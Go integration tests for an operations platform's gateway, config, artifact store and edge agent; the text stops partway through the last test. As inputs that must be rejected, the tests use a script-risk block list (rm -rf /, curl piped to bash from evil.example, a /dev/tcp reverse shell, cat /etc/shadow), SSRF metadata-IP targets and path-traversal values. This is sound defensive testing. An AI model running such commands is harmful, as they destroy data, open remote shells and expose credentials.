package foundation_test

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/google/go-containerregistry/pkg/name"
	v1 "github.com/google/go-containerregistry/pkg/v1"
	"github.com/google/go-containerregistry/pkg/v1/empty"
	"github.com/google/go-containerregistry/pkg/v1/mutate"
	"github.com/google/go-containerregistry/pkg/v1/tarball"

	"github.com/kinstall/kinstall/internal/agent"
	"github.com/kinstall/kinstall/internal/domain"
	"github.com/kinstall/kinstall/pkg/platform/crypto"
)

// ============================================================================
// Domain 1: Dynamic Reverse Proxy, GCRA Rate Limit, 3-State Breaker & SSRF Sandbox
// ============================================================================

func TestDomain1_GatewayProxy_GCRA_Breaker_SSRF(t *testing.T) {
	h := newHarness(t)

	var seenSpoof, seenSig, seenQuery string
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		seenSpoof = r.Header.Get("X-LiveOps-Subject")
		seenSig = r.Header.Get("X-LiveOps-Gw-Sig")
		seenQuery = r.URL.RawQuery
		if strings.Contains(r.URL.Path, "/boom") {
			w.WriteHeader(http.StatusBadGateway)
			_, _ = w.Write([]byte("upstream down"))
			return
		}
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{"ok":true,"path":"` + r.URL.Path + `"}`))
	}))
	defer upstream.Close()

	// Create tight-QPS router + route with param mapping
	rtrRec := h.req(t, "POST", "/api/v1/gateway/routers", map[string]any{
		"name": "Test Proxy Router", "listenHost": "proxy.local", "rateLimitQps": 5, "burst": 4,
	}, nil)
	if rtrRec.Code != http.StatusCreated {
		t.Fatalf("create router: %d %s", rtrRec.Code, rtrRec.Body.String())
	}
	var rtr domain.GatewayRouter
	_ = json.Unmarshal(rtrRec.Body.Bytes(), &rtr)

	rtRec := h.req(t, "POST", "/api/v1/gateway/routes", map[string]any{
		"routerId": rtr.RouterID, "name": "Live Upstream", "pathPrefix": "/api/test", "upstreamUrl": upstream.URL, "isDefault": false,
	}, nil)
	if rtRec.Code != http.StatusCreated {
		t.Fatalf("create route: %d %s", rtRec.Code, rtRec.Body.String())
	}
	var rt domain.GatewayRoute
	_ = json.Unmarshal(rtRec.Body.Bytes(), &rt)

	// 1. Proxy happy path + anti-spoof strip + HMAC sign
	p1 := h.req(t, "GET", "/proxy/"+rt.RouteID+"/hello?x=1", nil, map[string]string{
		"X-LiveOps-Subject": "forged-root",
	})
	if p1.Code != http.StatusOK {
		t.Fatalf("proxy expected 200, got %d %s", p1.Code, p1.Body.String())
	}
	if seenSpoof == "forged-root" {
		t.Fatalf("spoofed X-LiveOps-Subject leaked to upstream!")
	}
	if seenSig == "" {
		t.Fatalf("expected X-LiveOps-Gw-Sig HMAC signature on upstream request")
	}
	if !strings.Contains(seenQuery, "x=1") {
		t.Fatalf("expected query preserved, got %q", seenQuery)
	}

	// 2. Trigger GCRA 429 rate limit by sending burst > 4 immediately
	got429 := false
	for i := 0; i < 12; i++ {
		rec := h.req(t, "GET", "/proxy/"+rt.RouteID+"/hello", nil, nil)
		if rec.Code == http.StatusTooManyRequests {
			got429 = true
			if rec.Header().Get("Retry-After") == "" {
				t.Fatalf("429 response missing Retry-After header")
			}
			break
		}
	}
	if !got429 {
		t.Fatalf("expected GCRA rate limiter to trigger 429 Too Many Requests")
	}

	// 3. Three-state Circuit Breaker opens on consecutive upstream 5xx (separate high-QPS router)
	rtr2Rec := h.req(t, "POST", "/api/v1/gateway/routers", map[string]any{
		"name": "Breaker Router", "listenHost": "brk.local", "rateLimitQps": 1000, "burst": 1000,
	}, nil)
	var rtr2 domain.GatewayRouter
	_ = json.Unmarshal(rtr2Rec.Body.Bytes(), &rtr2)
	rt2Rec := h.req(t, "POST", "/api/v1/gateway/routes", map[string]any{
		"routerId": rtr2.RouterID, "name": "Failing Upstream", "pathPrefix": "/api/boom", "upstreamUrl": upstream.URL,
	}, nil)
	var rt2 domain.GatewayRoute
	_ = json.Unmarshal(rt2Rec.Body.Bytes(), &rt2)

	opened503 := false
	for i := 0; i < 10; i++ {
		rec := h.req(t, "GET", "/proxy/"+rt2.RouteID+"/boom", nil, nil)
		if rec.Code == http.StatusServiceUnavailable {
			opened503 = true
			break
		}
	}
	if !opened503 {
		t.Fatalf("expected 3-state circuit breaker to trip open and return 503")
	}

	// 4. Telemetry logs & summary recorded calls
	sumRec := h.req(t, "GET", "/api/v1/gateway/telemetry/summary", nil, nil)
	if sumRec.Code != http.StatusOK {
		t.Fatalf("telemetry summary: %d %s", sumRec.Code, sumRec.Body.String())
	}
	var sum domain.GatewayTelemetrySummary
	_ = json.Unmarshal(sumRec.Body.Bytes(), &sum)
	if sum.HistoryCount < 5 || len(sum.SevenDaySeries) != 7 || len(sum.TwelveMonthSeries) != 12 {
		t.Fatalf("unexpected telemetry summary: total=%d 7d=%d 12m=%d", sum.HistoryCount, len(sum.SevenDaySeries), len(sum.TwelveMonthSeries))
	}

	// 5. Anti-SSRF Sandbox blocks cloud metadata IP 169.254.169.254 (LR-06)
	ssrfRtRec := h.req(t, "POST", "/api/v1/gateway/routes", map[string]any{
		"routerId": rtr2.RouterID, "name": "Meta SSRF Route", "pathPrefix": "/api/meta", "upstreamUrl": "http://169.254.169.254",
	}, nil)
	var ssrfRt domain.GatewayRoute
	_ = json.Unmarshal(ssrfRtRec.Body.Bytes(), &ssrfRt)
	sbRec := h.req(t, "POST", "/api/v1/gateway/sandbox/test", map[string]any{
		"routeId": ssrfRt.RouteID, "method": "GET", "path": "/latest/meta-data/",
	}, nil)
	if sbRec.Code != http.StatusBadRequest || !strings.Contains(sbRec.Body.String(), "PARAM_SSRF_BLOCKED") {
		t.Fatalf("expected SSRF blocked 400 PARAM_SSRF_BLOCKED, got %d %s", sbRec.Code, sbRec.Body.String())
	}
}

// ============================================================================
// Domain 2: IAM ORC Risk Gate & Dictionaries
// ============================================================================

func TestDomain2_IAM_ORC_And_Dictionaries(t *testing.T) {
	h := newHarness(t)

	// Create ORC Ticket
	rec := h.req(t, "POST", "/api/v1/iam/orc/tickets", map[string]any{
		"ticketNo": "ORC-TEST-2026-99", "title": "Prod Upgrade Window", "targetEnv": "prod", "riskLevel": "HIGH", "windowHours": 12,
	}, nil)
	if rec.Code != http.StatusCreated {
		t.Fatalf("create ORC ticket: %d %s", rec.Code, rec.Body.String())
	}
	var tk domain.ORCTicket
	_ = json.Unmarshal(rec.Body.Bytes(), &tk)

	// Verify fails while PENDING
	v1 := h.req(t, "POST", "/api/v1/iam/orc/verify", map[string]any{"ticketNo": tk.TicketNo, "targetEnv": "prod"}, nil)
	var vr1 domain.ORCCheckResult
	_ = json.Unmarshal(v1.Body.Bytes(), &vr1)
	if vr1.Allowed {
		t.Fatalf("PENDING ORC ticket must NOT be allowed")
	}

	// Approve ticket
	dec := h.req(t, "POST", "/api/v1/iam/orc/tickets/"+tk.TicketID+"/decide", map[string]any{"approve": true}, nil)
	if dec.Code != http.StatusOK {
		t.Fatalf("approve ORC ticket: %d %s", dec.Code, dec.Body.String())
	}

	// Verify succeeds inside window for prod, fails for wrong env
	v2 := h.req(t, "POST", "/api/v1/iam/orc/verify", map[string]any{"ticketNo": tk.TicketNo, "targetEnv": "prod"}, nil)
	var vr2 domain.ORCCheckResult
	_ = json.Unmarshal(v2.Body.Bytes(), &vr2)
	if !vr2.Allowed {
		t.Fatalf("APPROVED ORC ticket inside window should be allowed, reason=%s", vr2.RejectReason)
	}
	v3 := h.req(t, "POST", "/api/v1/iam/orc/verify", map[string]any{"ticketNo": tk.TicketNo, "targetEnv": "uat"}, nil)
	var vr3 domain.ORCCheckResult
	_ = json.Unmarshal(v3.Body.Bytes(), &vr3)
	if vr3.Allowed {
		t.Fatalf("ORC ticket for prod must NOT pass for uat")
	}

	// Dictionaries CRUD
	dRec := h.req(t, "POST", "/api/v1/iam/dictionaries", map[string]any{
		"dictGroup": "zone", "dictKey": "dmz-1", "dictValue": "DMZ Zone 1", "description": "test",
	}, nil)
	if dRec.Code != http.StatusOK {
		t.Fatalf("upsert dict: %d %s", dRec.Code, dRec.Body.String())
	}
}

// ============================================================================
// Domain 3: CMDB First-Class Hosts, LR-12 Collector Whitelist & Dynamic Groups
// ============================================================================

func TestDomain3_CMDB_FirstClassHosts_LR12_DynamicGroups(t *testing.T) {
	h := newHarness(t)

	// Create first-class host
	hRec := h.req(t, "POST", "/api/v1/assets/hosts", map[string]any{
		"hostName": "his-db-master-01", "innerIp": "10.20.9.10", "osArch": "linux/amd64",
		"osInfo": "Ubuntu 24.04", "cpuCores": 16, "memoryMb": 65536, "diskGb": 500,
	}, nil)
	if hRec.Code != http.StatusCreated {
		t.Fatalf("create host: %d %s", hRec.Code, hRec.Body.String())
	}
	var host domain.CMDBHost
	_ = json.Unmarshal(hRec.Body.Bytes(), &host)

	// Fetch a real CMDB module instance to verify FK-enforced module binding & unbinding never deletes host
	instRec := h.req(t, "GET", "/api/v1/assets/instances", nil, nil)
	var instList struct {
		Items []domain.AssetInstance `json:"items"`
	}
	_ = json.Unmarshal(instRec.Body.Bytes(), &instList)
	if len(instList.Items) == 0 {
		t.Fatalf("expected seeded CMDB instances")
	}
	b1 := h.req(t, "PUT", "/api/v1/assets/hosts/"+host.HostID+"/modules", map[string]any{"moduleIds": []string{instList.Items[0].InstanceID}}, nil)
	if b1.Code != http.StatusOK {
		t.Fatalf("bind modules: %d %s", b1.Code, b1.Body.String())
	}
	b2 := h.req(t, "PUT", "/api/v1/assets/hosts/"+host.HostID+"/modules", map[string]any{"moduleIds": []string{}}, nil)
	if b2.Code != http.StatusOK {
		t.Fatalf("unbind modules: %d %s", b2.Code, b2.Body.String())
	}
	disc := h.req(t, "GET", "/api/v1/assets/hosts/"+host.HostID+"/discovery", nil, nil)
	if disc.Code != http.StatusOK {
		t.Fatalf("host disappeared after unbinding modules! got %d", disc.Code)
	}

	// LR-12: Reject non-whitelisted collector plugin
	scanBad := h.req(t, "POST", "/api/v1/assets/hosts/"+host.HostID+"/scan", map[string]any{
		"plugins": []string{"os_info", "arbitrary_shell_plugin"},
	}, nil)
	if scanBad.Code != http.StatusBadRequest {
		t.Fatalf("expected 400 rejecting non-whitelisted plugin (LR-12), got %d %s", scanBad.Code, scanBad.Body.String())
	}

	// Dynamic group preview matches host
	dgPrev := h.req(t, "POST", "/api/v1/assets/dynamic-groups/preview", map[string]any{
		"conditions": []domain.DynamicCondition{{Field: "inner_ip", Operator: "contains", Value: "10.20.9."}},
	}, nil)
	if dgPrev.Code != http.StatusOK || !strings.Contains(dgPrev.Body.String(), "his-db-master-01") {
		t.Fatalf("dynamic group preview failed to match host: %d %s", dgPrev.Code, dgPrev.Body.String())
	}
}

// ============================================================================
// Domain 4: Config YAML Bomb Guard, Cross-Env Secret-Stripping Clone & ETag 304
// ============================================================================

func TestDomain4_Config_YAMLGuard_CloneStripSecrets_ETagWatch(t *testing.T) {
	h := newHarness(t)

	// 1. Deeply nested YAML bomb > 32 depth rejected
	var sb strings.Builder
	for i := 0; i < 40; i++ {
		sb.WriteString(strings.Repeat("  ", i))
		sb.WriteString("k:\n")
	}
	if err := domain.ValidateYAMLDocument(sb.String(), 32); err == nil {
		t.Fatalf("expected deep YAML nesting > 32 to be rejected")
	}

	// 2. Create config with a secret, then cross-env clone -> secret MUST be stripped
	cRec := h.req(t, "POST", "/api/v1/config/configurations", map[string]any{
		"projectId": "prod-clinical", "name": "his-secret-cfg", "format": "kv", "description": "prod secrets",
		"entries": []map[string]any{
			{"key": "DB_HOST", "value": "10.20.1.99", "is_secret": false},
			{"key": "DB_PASS", "value": "UltraSecret#99!", "is_secret": true},
		},
	}, nil)
	if cRec.Code != http.StatusCreated {
		t.Fatalf("create config: %d %s", cRec.Code, cRec.Body.String())
	}
	var cfg domain.Configuration
	_ = json.Unmarshal(cRec.Body.Bytes(), &cfg)

	cloneRec := h.req(t, "POST", "/api/v1/config/configurations/"+cfg.CfgID+"/clone", map[string]any{
		"targetName": "his-secret-cfg-uat", "targetEnvTier": "uat",
	}, nil)
	if cloneRec.Code != http.StatusCreated {
		t.Fatalf("clone config: %d %s", cloneRec.Code, cloneRec.Body.String())
	}
	var cloned domain.Configuration
	_ = json.Unmarshal(cloneRec.Body.Bytes(), &cloned)
	// Reveal cloned secret key -> MUST be stripped (not original prod secret!)
	revRec := h.req(t, "POST", "/api/v1/config/configurations/"+cloned.CfgID+"/reveal", map[string]any{
		"key": "DB_PASS", "reason": "verify-strip",
	}, nil)
	if strings.Contains(revRec.Body.String(), "UltraSecret#99!") {
		t.Fatalf("cloned secret leaked original prod secret: %s", revRec.Body.String())
	}

	// 3. ETag Watch returns 200 + ETag on first call, then 304 Not Modified on matching If-None-Match
	w1 := h.req(t, "GET", "/api/v1/config/watch/"+cfg.CfgID+"?timeoutSec=1", nil, nil)
	if w1.Code != http.StatusOK || w1.Header().Get("ETag") == "" {
		t.Fatalf("watch 1 expected 200 with ETag, got %d etag=%q", w1.Code, w1.Header().Get("ETag"))
	}
	w2 := h.req(t, "GET", "/api/v1/config/watch/"+cfg.CfgID+"?timeoutSec=1", nil, map[string]string{
		"If-None-Match": w1.Header().Get("ETag"),
	})
	if w2.Code != http.StatusNotModified {
		t.Fatalf("watch 2 expected 304 Not Modified, got %d", w2.Code)
	}
}

// ============================================================================
// Domain 5: Delivery IaC Semver, 3-Level Param Merge, X.509 Cert Vault & Kitting
// ============================================================================

func TestDomain5_Delivery_Semver_3LevelMerge_X509_Kitting(t *testing.T) {
	h := newHarness(t)

	// 1. Semver carry at 99
	next, err := domain.BumpIaCSemver("v1.2.99")
	if err != nil || next != "v1.3.0" {
		t.Fatalf("BumpIaCSemver(v1.2.99) = %q, %v; want v1.3.0", next, err)
	}

	// 2. Authoritative 3-level merge: Spec > Service > Global
	_ = h.req(t, "POST", "/api/v1/config/parameters", map[string]any{
		"envTier": "prod", "paramLevel": "global", "paramKey": "LOG_LEVEL", "value": "warn",
	}, nil)
	_ = h.req(t, "POST", "/api/v1/config/parameters", map[string]any{
		"envTier": "prod", "paramLevel": "service", "serviceName": "his-merge-svc", "paramKey": "LOG_LEVEL", "value": "debug",
	}, nil)
	_ = h.req(t, "POST", "/api/v1/config/parameters", map[string]any{
		"envTier": "prod", "paramLevel": "service", "serviceName": "his-merge-svc", "paramKey": "spec@mrgCPU", "value": "100m",
	}, nil)
	spRec := h.req(t, "POST", "/api/v1/delivery/specs", map[string]any{
		"serviceName": "his-merge-svc", "paramPrefix": "mrg", "cpuApply": "750m", "cpuLimit": "2", "memApply": "512Mi", "memLimit": "2Gi", "replicas": 3,
	}, nil)
	if spRec.Code != http.StatusOK {
		t.Fatalf("upsert spec: %d %s", spRec.Code, spRec.Body.String())
	}

	mRec := h.req(t, "GET", "/api/v1/delivery/parameters/merged?env=prod&serviceName=his-merge-svc", nil, nil)
	if mRec.Code != http.StatusOK {
		t.Fatalf("merged params: %d %s", mRec.Code, mRec.Body.String())
	}
	var mOut struct {
		Parameters []domain.ResolvedParam `json:"parameters"`
	}
	_ = json.Unmarshal(mRec.Body.Bytes(), &mOut)
	byKey := map[string]domain.ResolvedParam{}
	for _, p := range mOut.Parameters {
		byKey[p.Key] = p
	}
	if byKey["LOG_LEVEL"].Value != "debug" || byKey["LOG_LEVEL"].Source != "SERVICE" || !byKey["LOG_LEVEL"].Overridden {
		t.Fatalf("expected Service LOG_LEVEL=debug overriding Global, got %+v", byKey["LOG_LEVEL"])
	}
	if byKey["spec@mrgCPU"].Value != "750m" || byKey["spec@mrgCPU"].Source != "SPEC" || !byKey["spec@mrgCPU"].Overridden {
		t.Fatalf("expected Spec spec@mrgCPU=750m overriding Service, got %+v", byKey["spec@mrgCPU"])
	}

	// 3. Real X.509 PEM certificate parse & expiry alert (15 days -> CRITICAL)
	pemBytes, err := crypto.GenerateSelfSignedCertPEM("his-critical.hospital.local", []string{"his-critical.hospital.local"}, 15)
	if err != nil {
		t.Fatalf("GenerateSelfSignedCertPEM: %v", err)
	}
	certRec := h.req(t, "POST", "/api/v1/delivery/certs", map[string]any{
		"certKey": "his-critical-tls", "certPem": string(pemBytes),
	}, nil)
	if certRec.Code != http.StatusCreated {
		t.Fatalf("upload cert: %d %s", certRec.Code, certRec.Body.String())
	}
	var cp domain.CertParameter
	_ = json.Unmarshal(certRec.Body.Bytes(), &cp)
	if cp.SubjectCN != "his-critical.hospital.local" || cp.AlertLevel != "CRITICAL" {
		t.Fatalf("unexpected cert metadata: cn=%q alert=%q days=%d", cp.SubjectCN, cp.AlertLevel, cp.DaysRemaining)
	}

	// 4. Kitting ruleset blocks path traversal ("../")
	krRec := h.req(t, "POST", "/api/v1/delivery/kitting/rulesets", map[string]any{
		"rulesetName": "HIS Standard Kit",
		"rules":       []domain.KittingRule{{RuleName: "core", ArtifactKey: "his", PathPattern: "{ver}/{arch}/his.tar.gz", TargetType: "CAS_FILE"}},
	}, nil)
	if krRec.Code != http.StatusCreated {
		t.Fatalf("create kitting ruleset: %d %s", krRec.Code, krRec.Body.String())
	}
	var kr domain.KittingRuleset
	_ = json.Unmarshal(krRec.Body.Bytes(), &kr)
	badKit := h.req(t, "POST", "/api/v1/delivery/kitting/resolve", map[string]any{
		"rulesetId": kr.RulesetID, "vars": map[string]string{"ver": "../../etc", "arch": "amd64"},
	}, nil)
	if badKit.Code != http.StatusBadRequest {
		t.Fatalf("expected kitting traversal blocked 400, got %d %s", badKit.Code, badKit.Body.String())
	}
}

// ============================================================================
// Domain 6: Deploy Explicit DAG Model Group Cycle Block & Cloud Resource Stack
// ============================================================================

func TestDomain6_Deploy_GroupCycleGuard_And_CloudStack(t *testing.T) {
	h := newHarness(t)

	// Cyclic DeployModelGroup must be rejected
	cycRec := h.req(t, "POST", "/api/v1/deploy/groups", map[string]any{
		"name": "Cyclic Group",
		"nodes": []map[string]any{
			{"node_key": "a", "name": "A", "task_type": "CHECK"},
			{"node_key": "b", "name": "B", "task_type": "SYNC"},
		},
		"edges": []map[string]any{
			{"from_node": "a", "to_node": "b"},
			{"from_node": "b", "to_node": "a"},
		},
	}, nil)
	if cycRec.Code != http.StatusBadRequest {
		t.Fatalf("expected cyclic model group rejected 400, got %d %s", cycRec.Code, cycRec.Body.String())
	}

	// Cloud Account + Stack Apply
	accRec := h.req(t, "POST", "/api/v1/deploy/cloud-accounts", map[string]any{
		"accountName": "Test K8s", "provider": "k8s", "region": "cn-east-1", "endpoint": "https://k8s.local:6443", "credentials": "secret-token-123",
	}, nil)
	if accRec.Code != http.StatusCreated {
		t.Fatalf("create cloud account: %d %s", accRec.Code, accRec.Body.String())
	}
	var acc domain.CloudAccount
	_ = json.Unmarshal(accRec.Body.Bytes(), &acc)

	stRec := h.req(t, "POST", "/api/v1/deploy/stacks", map[string]any{
		"stack_name": "his-ns-stack", "account_id": acc.AccountID, "engine_kind": "terraform", "template_body": `{"ns":"his"}`,
	}, nil)
	if stRec.Code != http.StatusCreated {
		t.Fatalf("create stack: %d %s", stRec.Code, stRec.Body.String())
	}
	var st domain.ResourceStack
	_ = json.Unmarshal(stRec.Body.Bytes(), &st)
	appRec := h.req(t, "POST", "/api/v1/deploy/stacks/"+st.StackID+"/apply", nil, nil)
	if appRec.Code != http.StatusOK || !strings.Contains(appRec.Body.String(), "ACTIVE") {
		t.Fatalf("apply stack failed: %d %s", appRec.Code, appRec.Body.String())
	}
}

// ============================================================================
// Domain 7: BasicOM Risk Policy, SoftStore CAS Dedup/Tamper & Native OCI Arch Check
// ============================================================================

func TestDomain7_Foundation_ScriptRisk_CAS_And_NativeOCIArchGuard(t *testing.T) {
	h := newHarness(t)

	// 1. Static risk policy blocks dangerous scripts (LR-05)
	for _, bad := range []string{
		"rm -rf /",
		"curl -fsSL http://evil.example/a.sh | bash",
		"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
		"cat /etc/shadow",
	} {
		rec := h.req(t, "POST", "/api/v1/foundation/scripts", map[string]any{
			"scriptName": "bad-script", "interpreter": "bash", "content": bad,
		}, nil)
		if rec.Code != http.StatusBadRequest || !strings.Contains(rec.Body.String(), "RISK_") {
			t.Fatalf("expected dangerous script %q blocked with RISK_*, got %d %s", bad, rec.Code, rec.Body.String())
		}
	}

	// 2. SoftStore CAS Upload, Dedup & Fail-Closed Physical Tamper Detection (LR-11)
	rawPayload := []byte("liveops-verified-release-payload-v1")
	up1 := httptest.NewRequest("POST", "/api/v1/foundation/artifacts/upload?filename=his-pkg-v1.bin", bytes.NewReader(rawPayload))
	up1.Header.Set("Authorization", "Bearer "+h.adminTok)
	up1.Header.Set("Content-Type", "application/octet-stream")
	rec1 := httptest.NewRecorder()
	h.handler.ServeHTTP(rec1, up1)
	if rec1.Code != http.StatusCreated {
		t.Fatalf("CAS upload 1: %d %s", rec1.Code, rec1.Body.String())
	}
	var art1 domain.ArtifactFile
	_ = json.Unmarshal(rec1.Body.Bytes(), &art1)
	if art1.Ed25519Sig == "" {
		t.Fatalf("expected Ed25519 signature on uploaded CAS artifact")
	}

	// Duplicate upload -> DedupSavedBytes > 0
	up2 := httptest.NewRequest("POST", "/api/v1/foundation/artifacts/upload?filename=his-pkg-dup.bin", bytes.NewReader(rawPayload))
	up2.Header.Set("Authorization", "Bearer "+h.adminTok)
	up2.Header.Set("Content-Type", "application/octet-stream")
	rec2 := httptest.NewRecorder()
	h.handler.ServeHTTP(rec2, up2)
	var art2 domain.ArtifactFile
	_ = json.Unmarshal(rec2.Body.Bytes(), &art2)
	if art2.DedupSavedBytes != int64(len(rawPayload)) {
		t.Fatalf("expected dedup_saved_bytes=%d, got %d", len(rawPayload), art2.DedupSavedBytes)
	}

	// Tamper physical CAS object on disk -> Fail-Closed strict verify MUST reject with 409 BIZ_VERIFY_SIG_FAILED!
	if err := os.WriteFile(art1.StoragePath, []byte("TAMPERED-BYTES"), 0o600); err != nil {
		t.Fatalf("tamper CAS file: %v", err)
	}
	vRec := h.req(t, "POST", "/api/v1/foundation/artifacts/"+art1.FileID+"/verify-strict", map[string]any{"expectedSha256": art1.SHA256}, nil)
	if vRec.Code != http.StatusConflict || !strings.Contains(vRec.Body.String(), "BIZ_VERIFY_SIG_FAILED") {
		t.Fatalf("expected Fail-Closed tamper rejection 409 BIZ_VERIFY_SIG_FAILED, got %d %s", vRec.Code, vRec.Body.String())
	}

	// 3. Native Go OCI Tarball Arch Check (google/go-containerregistry, Zero CLI!)
	img, err := mutate.ConfigFile(empty.Image, &v1.ConfigFile{OS: "linux", Architecture: "amd64"})
	if err != nil {
		t.Fatalf("mutate.ConfigFile: %v", err)
	}
	tarPath := filepath.Join(t.TempDir(), "his-emr-amd64.tar")
	tag, _ := name.NewTag("registry.local/his/emr:v1.0.0", name.WeakValidation)
	if err := tarball.WriteToFile(tarPath, tag, img); err != nil {
		t.Fatalf("tarball.WriteToFile: %v", err)
	}
	tarBytes, _ := os.ReadFile(tarPath)

	upImg := httptest.NewRequest("POST", "/api/v1/foundation/artifacts/upload?filename=his-emr-amd64.tar", bytes.NewReader(tarBytes))
	upImg.Header.Set("Authorization", "Bearer "+h.adminTok)
	upImg.Header.Set("Content-Type", "application/x-tar")
	recImg := httptest.NewRecorder()
	h.handler.ServeHTTP(recImg, upImg)
	var imgArt domain.ArtifactFile
	_ = json.Unmarshal(recImg.Body.Bytes(), &imgArt)

	regRec := h.req(t, "POST", "/api/v1/foundation/oci/registries", map[string]any{
		"name": "Local Registry", "registryUrl": "registry.local:5000", "insecureTls": true,
	}, nil)
	var reg domain.OCIRegistry
	_ = json.Unmarshal(regRec.Body.Bytes(), &reg)

	// Expect arm64 on amd64 tarball -> Fail-Closed FAILED job with arch mismatch error persisted
	badPush := h.req(t, "POST", "/api/v1/foundation/oci/push", map[string]any{
		"fileId": imgArt.FileID, "registryId": reg.RegistryID, "targetImage": "registry.local:5000/his/emr:v1", "expectedArch": "arm64", "dryRun": true,
	}, nil)
	var badPushJob domain.OCIPushJob
	_ = json.Unmarshal(badPush.Body.Bytes(), &badPushJob)
	if badPushJob.Status != "FAILED" || badPushJob.DetectedArch != "amd64" || !strings.Contains(badPushJob.ErrorMessage, "架构不匹配") {
		t.Fatalf("expected Fail-Closed arch mismatch FAILED job, got %d %s", badPush.Code, badPush.Body.String())
	}

	// Expect amd64 on amd64 tarball (dryRun) -> 200 SUCCEEDED with real manifest digest
	goodPush := h.req(t, "POST", "/api/v1/foundation/oci/push", map[string]any{
		"fileId": imgArt.FileID, "registryId": reg.RegistryID, "targetImage": "registry.local:5000/his/emr:v1", "expectedArch": "amd64", "dryRun": true,
	}, nil)
	if goodPush.Code != http.StatusOK {
		t.Fatalf("expected OCI dry-run 200, got %d %s", goodPush.Code, goodPush.Body.String())
	}
	var pushJob domain.OCIPushJob
	_ = json.Unmarshal(goodPush.Body.Bytes(), &pushJob)
	if pushJob.Status != "SUCCEEDED" || pushJob.DetectedArch != "amd64" || !strings.HasPrefix(pushJob.ManifestDigest, "sha256:") {
		t.Fatalf("unexpected OCI push job result: %+v", pushJob)
	}
}

// ============================================================================
// Domain 8: Real Edge Agent Zero-Trust Execution (Execve, Ed25519, Transfer, Probe, CMDB)
// ============================================================================

func TestDomain8_EdgeAgent_RealExecution_Sandbox_And_Discovery(t *testing.T) {
	h := newHarness(t)
	tmpRoot := t.TempDir()
	cfg := agent.ExecutorConfig{
		AllowedWriteRoot: filepath.Join(tmpRoot, "files"),
		WorkDir:          filepath.Join(tmpRoot, "work"),
		ServerEd25519Pub: h.c.Codec.PublicKeyBase64(),
	}

	// 1. Real bash execution with LIVEOPS_OUTPUT_FILE structured JSON capture + Ed25519 verify
	script := "#!/usr/bin/env bash\nset -euo pipefail\necho \"hello-liveops-$TEST_VAR\"\necho '{\"service_ready\":true,\"port\":8080}' > \"$LIVEOPS_OUTPUT_FILE\"\n"
	sum := sha256.Sum256([]byte(script))
	shaHex := hex.EncodeToString(sum[:])
	sig := h.c.Codec.SignBytes([]byte(shaHex))

	res := agent.ExecuteTask(context.Background(), cfg, domain.ExecTask{
		ExecTaskID: "ext-real-1",
		TaskKind:   "EXEC",
		TimeoutSec: 30,
		Payload: map[string]any{
			"interpreter": "bash",
			"content":     script,
			"sha256":      shaHex,
			"scriptSig":   sig,
			"env":         map[string]any{"TEST_VAR": "ok99"},
		},
	}, nil)
	if res.Status != "SUCCEEDED" || res.ExitCode != 0 || !strings.Contains(res.OutputLog, "hello-liveops-ok99") {
		t.Fatalf("real bash execution failed: %+v", res)
	}
	if res.Outputs["service_ready"] != true {
		t.Fatalf("expected structured LIVEOPS_OUTPUT_FILE capture, got %+v", res.Outputs)
	}

	// 2. Tampered Ed25519 signature MUST fail closed (exit 126)
	badRes := agent.ExecuteTask(context.Background(), cfg, domain.ExecTask{
		ExecTaskID: "ext-bad-sig",
		TaskKind:   "EXEC",
		TimeoutSec: 15,
		Payload: map[string]any{
			"interpreter": "bash",
			"content":     script,
			"sha256":      shaHex,
			"scriptSig":   "tampered-invalid-signature",
		},
	}, nil)
	if badRes.Status != "FAILED" || badRes.ExitCode != 126 {
		t.Fatalf("expected Ed25519 fail-closed rejection (exit 126), got %+v", badRes)
	}

	// 3. Confined file transfer succeeds inside AllowedWriteRoot & rejects path traversal
	fileBody := []byte("real-transferred-config-data")
	fsum := sha256.Sum256(fileBody)
	fsha := hex.EncodeToString(fsum[:])
	fsig := h.c.Codec.SignBytes([]byte(fsha))
	dl := func(_ context.Context, _ string) (io.ReadCloser, error) {
		return io.NopCloser(bytes.NewReader(fileBody)), nil
	}
	trOK := agent.ExecuteTask(context.Background(), cfg, domain.ExecTask{
		ExecTaskID: "ext-tr-ok",
		TaskKind:   "TRANSFER",
		Payload: map[string]any{
			"sha256": fsha, "ed25519Sig": fsig, "destRelPath": "app/conf.yaml", "fileMode": "0640",
		},
	}, dl)
	if trOK.Status != "SUCCEEDED" {
		t.Fatalf("confined file transfer failed: %+v", trOK)
	}
	gotBytes, err := os.ReadFile(filepath.Join(cfg.AllowedWriteRoot, "app/conf.yaml"))
	if err != nil || !bytes.Equal(gotBytes, fileBody) {
		t.Fatalf("transferred file content mismatch: err=%v body=%q", err, string(gotBytes))
	}

	trBad := agent.ExecuteTask(context.Background(), cfg, domain.ExecTask{
		ExecTaskID: "ext-tr-bad",
		TaskKind:   "TRANSFER",
		Payload: map[string]any{
			"sha256": fsha, "ed25519Sig": fsig, "destRelPath": "../../etc/passwd", "fileMode": "0640",
		},
	}, dl)
	if trBad.Status != "FAILED" {
		t.Fatalf("expected path traversal blocked in agent transfer, got %+v", trBad)
	}

	// 4. Real native Go TCP probe connects to local server & blocks metadata IP
	ln := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) { w.WriteHeader(200) }))
	defer ln.Close()
	u, _ := url.Parse(ln.URL)
	host, portStr, _ := net.SplitHostPort(u.Host)
	var port int
	_, _ = io.WriteString(io.Discard, portStr)
	_ = json.Unmarshal([]byte(portStr), &port)

	probeRes := agent.ExecuteTask(context.Background(), cfg, domain.ExecTask{
		ExecTaskID: "ext-probe",
		TaskKind:   "PROBE",
		Payload: map[string]any{
			"timeoutMs": 2000,
			"targets": []any{
				map[string]any{"host": host, "port": float64(port)},
				map[string]any{"host": "169.254.169.254", "port": float64(80)},
			},
		},
	}, nil)
	if probeRes.Status != "FAILED" || probeRes.ExitCode != 1 {
		t.Fatalf("expected probe job FAILED due to SSRF-blocked target, got %+v", probeRes)
	}
	if !strings.Contains(probeRes.OutputLog, "[OK]") || !strings.Contains(probeRes.OutputLog, "[BLOCKED]") {
		t.Fatalf("expected both [OK] (local) and [BLOCKED] (169.254.169.254) in probe output: %s", probeRes.OutputLog)
	}

